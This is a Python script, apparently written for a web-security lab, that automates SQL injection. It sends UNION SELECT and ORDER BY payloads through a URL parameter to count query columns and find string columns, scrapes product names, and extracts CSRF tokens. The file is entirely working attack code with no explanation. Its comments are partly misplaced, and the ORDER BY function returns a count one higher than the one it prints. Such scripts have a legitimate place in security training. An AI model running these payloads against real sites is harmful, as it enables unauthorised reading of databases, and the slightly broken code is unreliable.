import requests
from bs4 import BeautifulSoup

session = requests.session()

# * Using UNION SELECT to determine the number of columns
def get_columns_union(url, field):
    cols=1
    while True:
        payload = f"' UNION SELECT null{', null'*(cols-1)} -- "
        response = session.get(url + field + payload)
        if 'Internal Server Error' not in response.text:
            print(f"Number of columns: {cols}")
            break
        cols += 1
    return cols

def get_columns_order_by(url, field):
    cols=1
    while True:
        payload = f"' ORDER BY {cols} -- "
        response = session.get(url + field + payload)
        if 'Internal Server Error' in response.text:
            print(f"Number of columns: {cols-1}")
            break
        cols += 1
    return cols

# * Using ORDER BY to determine the number of columns
def check_string_columns(url, field, n):
    for i in range(1, n+1):
        payload = "' UNION SELECT " + ", ".join(["null"]*(i-1) + ["'abcdefgh'"] + ["null"]*(n-i)) + " -- "
        response = session.get(url + field + payload)
        if 'abcdefgh' in response.text:
            print(f"Column {i} is a string column.")
        else:
            print(f"Column {i} is not a string column.")

# * print product names from the response
def print_product_names(html_response):
    soup = BeautifulSoup(html_response, 'html.parser')
    product_names = soup.select('.container-list-tiles h3')
    for product in product_names:
        print(product.text.strip())

# * extract CSRF token from the response
def extract_csrf_token(html_response):
    soup = BeautifulSoup(html_response, 'html.parser')
    csrf_token = soup.find('input', {'name': 'csrf'})['value']
    return csrf_token